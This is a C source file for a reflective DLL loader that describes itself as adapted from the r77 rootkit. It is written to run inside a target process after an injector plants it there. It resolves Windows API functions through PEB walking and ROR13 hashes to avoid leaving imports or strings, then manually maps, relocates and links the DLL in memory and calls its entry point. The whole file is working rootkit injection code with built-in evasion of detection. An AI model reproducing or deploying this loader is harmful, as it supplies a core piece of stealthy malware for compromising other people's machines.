/*
 * reflective.c - Reflective DLL loader (adapted from r77 rootkit)
 *
 * This is the entry point called by the injector after writing the DLL
 * into the target process. It manually loads the DLL from raw bytes in
 * memory: maps sections, resolves imports, applies relocations, sets
 * memory protections, and finally calls the real DllMain.
 *
 * IMPORTANT: This code must be position-independent. No switch
 * statements, no string literals stored in .rdata, no jump tables.
 * All function calls are resolved via PEB hashing.
 */

#include <windows.h>
#include <winternl.h>

/* ============================================================================
 * PEB resolution functions (defined in peb.c)
 * ============================================================================ */

extern LPVOID PebGetModuleHandle(DWORD moduleHash);
extern LPVOID PebGetProcAddress(DWORD moduleHash, DWORD functionHash);

/* ============================================================================
 * Pre-computed ROR13 hashes for modules and functions
 * ============================================================================ */

/* Module hashes (ROR13 over uppercase BaseDllName raw bytes) */
#define HASH_KERNEL32   0x6A4ABC5B
#define HASH_NTDLL      0x3CFA685D

/* Function hashes (ROR13 over function name ASCII) */
#define HASH_LOADLIBRARYA           0xEC0E4E8E
#define HASH_GETPROCADDRESS         0x7C0DFCAA
#define HASH_VIRTUALALLOC           0x91AFCA54
#define HASH_VIRTUALPROTECT         0x7946C61B
#define HASH_NTFLUSHINSTRUCTIONCACHE 0x534C0AB8

/* ============================================================================
 * IMAGE_RELOC helper structure
 * ============================================================================ */

typedef struct _IMAGE_RELOC {
    WORD offset : 12;
    WORD type   : 4;
} IMAGE_RELOC, *PIMAGE_RELOC;

/* ============================================================================
 * Section characteristics to memory protection flags
 * ============================================================================ */

static DWORD SectionCharacteristicsToProtection(DWORD characteristics) {
    BOOL execute = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
    BOOL read    = (characteristics & IMAGE_SCN_MEM_READ) != 0;
    BOOL write   = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;

    /* Map the 8 possible combinations to PAGE_* constants.
     * Using if-else chains instead of switch to avoid jump tables. */
    if (execute && read && write)  return PAGE_EXECUTE_READWRITE;
    if (execute && read && !write) return PAGE_EXECUTE_READ;
    if (execute && !read && write) return PAGE_EXECUTE_WRITECOPY;
    if (execute && !read && !write) return PAGE_EXECUTE;
    if (!execute && read && write)  return PAGE_READWRITE;
    if (!execute && read && !write) return PAGE_READONLY;
    if (!execute && !read && write) return PAGE_WRITECOPY;
    /* !execute && !read && !write */
    return PAGE_NOACCESS;
}

/* ============================================================================
 * ReflectiveDllMain - Main reflective loader entry point
 *
 * Called by the injector with dllBase pointing to the raw DLL image
 * in the target process's memory. Performs manual mapping and calls
 * the real DllMain(DLL_PROCESS_ATTACH).
 * ============================================================================ */

__declspec(dllexport) BOOL WINAPI ReflectiveDllMain(LPBYTE dllBase) {
    /* ---------------------------------------------------------------
     * Step 0: Resolve essential functions via PEB
     * --------------------------------------------------------------- */

    typedef HMODULE (WINAPI *fnLoadLibraryA)(LPCSTR);
    typedef FARPROC (WINAPI *fnGetProcAddress)(HMODULE, LPCSTR);
    typedef LPVOID  (WINAPI *fnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL    (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    typedef NTSTATUS (NTAPI *fnNtFlushInstructionCache)(HANDLE, PVOID, SIZE_T);

    fnLoadLibraryA          pLoadLibraryA          = (fnLoadLibraryA)PebGetProcAddress(HASH_KERNEL32, HASH_LOADLIBRARYA);
    fnGetProcAddress        pGetProcAddress        = (fnGetProcAddress)PebGetProcAddress(HASH_KERNEL32, HASH_GETPROCADDRESS);
    fnVirtualAlloc          pVirtualAlloc          = (fnVirtualAlloc)PebGetProcAddress(HASH_KERNEL32, HASH_VIRTUALALLOC);
    fnVirtualProtect        pVirtualProtect        = (fnVirtualProtect)PebGetProcAddress(HASH_KERNEL32, HASH_VIRTUALPROTECT);
    fnNtFlushInstructionCache pNtFlush             = (fnNtFlushInstructionCache)PebGetProcAddress(HASH_NTDLL, HASH_NTFLUSHINSTRUCTIONCACHE);

    if (!pLoadLibraryA || !pGetProcAddress || !pVirtualAlloc || !pVirtualProtect) {
        return FALSE;
    }

    /* ---------------------------------------------------------------
     * Step 1: Parse and validate PE headers from the raw DLL image
     * --------------------------------------------------------------- */

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)dllBase;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;

    /* Validate e_lfanew: must be after the DOS header and within a sane range */
    if (dosHeader->e_lfanew < (LONG)sizeof(IMAGE_DOS_HEADER) ||
        dosHeader->e_lfanew > 0x10000000) return FALSE;

    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(dllBase + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return FALSE;

    PIMAGE_OPTIONAL_HEADER optHeader = &ntHeaders->OptionalHeader;
    if (optHeader->SizeOfImage == 0 || optHeader->SizeOfHeaders == 0) return FALSE;

    /* ---------------------------------------------------------------
     * Step 2: Allocate memory for the mapped image
     * --------------------------------------------------------------- */

    LPBYTE imageBase = (LPBYTE)pVirtualAlloc(
        (LPVOID)optHeader->ImageBase,
        optHeader->SizeOfImage,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE);

    /* If preferred base is not available, let the OS choose */
    if (!imageBase) {
        imageBase = (LPBYTE)pVirtualAlloc(
            NULL,
            optHeader->SizeOfImage,
            MEM_RESERVE | MEM_COMMIT,
            PAGE_READWRITE);
    }

    if (!imageBase) return FALSE;

    /* ---------------------------------------------------------------
     * Step 3: Copy PE headers
     * --------------------------------------------------------------- */

    LPBYTE src = dllBase;
    LPBYTE dst = imageBase;
    for (DWORD i = 0; i < optHeader->SizeOfHeaders; i++) {
        dst[i] = src[i];
    }

    /* ---------------------------------------------------------------
     * Step 4: Copy sections
     * --------------------------------------------------------------- */

    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(ntHeaders);
    WORD numSections = ntHeaders->FileHeader.NumberOfSections;

    for (WORD i = 0; i < numSections; i++) {
        if (sections[i].SizeOfRawData == 0) continue;

        dst = imageBase + sections[i].VirtualAddress;
        src = dllBase + sections[i].PointerToRawData;

        for (DWORD j = 0; j < sections[i].SizeOfRawData; j++) {
            dst[j] = src[j];
        }
    }

    /* ---------------------------------------------------------------
     * Step 5: Process relocations
     * --------------------------------------------------------------- */

    ULONGLONG delta = (ULONGLONG)imageBase - (ULONGLONG)optHeader->ImageBase;

    if (delta != 0 && optHeader->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size > 0) {
        PIMAGE_BASE_RELOCATION reloc = (PIMAGE_BASE_RELOCATION)(
            imageBase + optHeader->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);

        while (reloc->VirtualAddress > 0) {
            LPBYTE relocPage = imageBase + reloc->VirtualAddress;
            DWORD numEntries = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(IMAGE_RELOC);
            PIMAGE_RELOC entries = (PIMAGE_RELOC)((LPBYTE)reloc + sizeof(IMAGE_BASE_RELOCATION));

            for (DWORD i = 0; i < numEntries; i++) {
                if (entries[i].type == IMAGE_REL_BASED_DIR64) {
                    *(ULONGLONG *)(relocPage + entries[i].offset) += delta;
                } else if (entries[i].type == IMAGE_REL_BASED_HIGHLOW) {
                    *(DWORD *)(relocPage + entries[i].offset) += (DWORD)delta;
                } else if (entries[i].type == IMAGE_REL_BASED_HIGH) {
                    *(WORD *)(relocPage + entries[i].offset) += HIWORD(delta);
                } else if (entries[i].type == IMAGE_REL_BASED_LOW) {
                    *(WORD *)(relocPage + entries[i].offset) += LOWORD(delta);
                }
                /* IMAGE_REL_BASED_ABSOLUTE (type 0) = padding, skip */
            }

            reloc = (PIMAGE_BASE_RELOCATION)((LPBYTE)reloc + reloc->SizeOfBlock);
        }
    }

    /* ---------------------------------------------------------------
     * Step 6: Resolve imports
     * --------------------------------------------------------------- */

    if (optHeader->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size > 0) {
        PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)(
            imageBase + optHeader->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);

        while (importDesc->Name) {
            LPCSTR moduleName = (LPCSTR)(imageBase + importDesc->Name);
            HMODULE hModule = pLoadLibraryA(moduleName);

            if (hModule) {
                PIMAGE_THUNK_DATA origThunk;
                PIMAGE_THUNK_DATA boundThunk;

                if (importDesc->OriginalFirstThunk) {
                    origThunk = (PIMAGE_THUNK_DATA)(imageBase + importDesc->OriginalFirstThunk);
                } else {
                    origThunk = (PIMAGE_THUNK_DATA)(imageBase + importDesc->FirstThunk);
                }
                boundThunk = (PIMAGE_THUNK_DATA)(imageBase + importDesc->FirstThunk);

                while (origThunk->u1.AddressOfData) {
#ifdef _WIN64
                    if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                        LPCSTR ordinal = (LPCSTR)(origThunk->u1.Ordinal & 0xFFFF);
#else
                    if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG32) {
                        LPCSTR ordinal = (LPCSTR)(origThunk->u1.Ordinal & 0xFFFF);
#endif
                        boundThunk->u1.Function = (ULONG_PTR)pGetProcAddress(hModule, ordinal);
                    } else {
                        PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)(
                            imageBase + origThunk->u1.AddressOfData);
                        boundThunk->u1.Function = (ULONG_PTR)pGetProcAddress(
                            hModule, (LPCSTR)importByName->Name);
                    }

                    origThunk++;
                    boundThunk++;
                }
            }

            importDesc++;
        }
    }

    /* ---------------------------------------------------------------
     * Step 7: Update ImageBase in mapped headers (BEFORE setting protection)
     * --------------------------------------------------------------- */

    {
        PIMAGE_NT_HEADERS mappedNtHeaders = (PIMAGE_NT_HEADERS)(imageBase + dosHeader->e_lfanew);
        mappedNtHeaders->OptionalHeader.ImageBase = (ULONG_PTR)imageBase;
    }

    /* ---------------------------------------------------------------
     * Step 8: Set proper memory protections per section
     * --------------------------------------------------------------- */

    for (WORD i = 0; i < numSections; i++) {
        if (sections[i].SizeOfRawData == 0 && sections[i].Misc.VirtualSize == 0) continue;

        DWORD protect = SectionCharacteristicsToProtection(sections[i].Characteristics);
        DWORD size = sections[i].Misc.VirtualSize;
        if (size == 0) size = sections[i].SizeOfRawData;

        /* Apply no-cache if specified */
        if (sections[i].Characteristics & IMAGE_SCN_MEM_NOT_CACHED) {
            protect |= PAGE_NOCACHE;
        }

        DWORD oldProtect;
        pVirtualProtect(
            imageBase + sections[i].VirtualAddress,
            size,
            protect,
            &oldProtect);
    }

    /* Protect PE headers as read-only */
    {
        DWORD oldProtect;
        pVirtualProtect(imageBase, optHeader->SizeOfHeaders, PAGE_READONLY, &oldProtect);
    }

    /* ---------------------------------------------------------------
     * Step 9: Flush instruction cache
     * --------------------------------------------------------------- */

    if (pNtFlush) {
        pNtFlush((HANDLE)-1, NULL, 0);
    }

    /* ---------------------------------------------------------------
     * Step 10: Call the real DllMain
     * --------------------------------------------------------------- */

    typedef BOOL (WINAPI *fnDllMain)(HMODULE, DWORD, LPVOID);

    fnDllMain pDllMain = (fnDllMain)(imageBase + optHeader->AddressOfEntryPoint);

    BOOL dllResult = pDllMain((HMODULE)imageBase, DLL_PROCESS_ATTACH, NULL);

    /* If DllMain returned FALSE (e.g., already-injected signature detected),
     * propagate the result so the injector can detect it and clean up. */
    return dllResult;
}
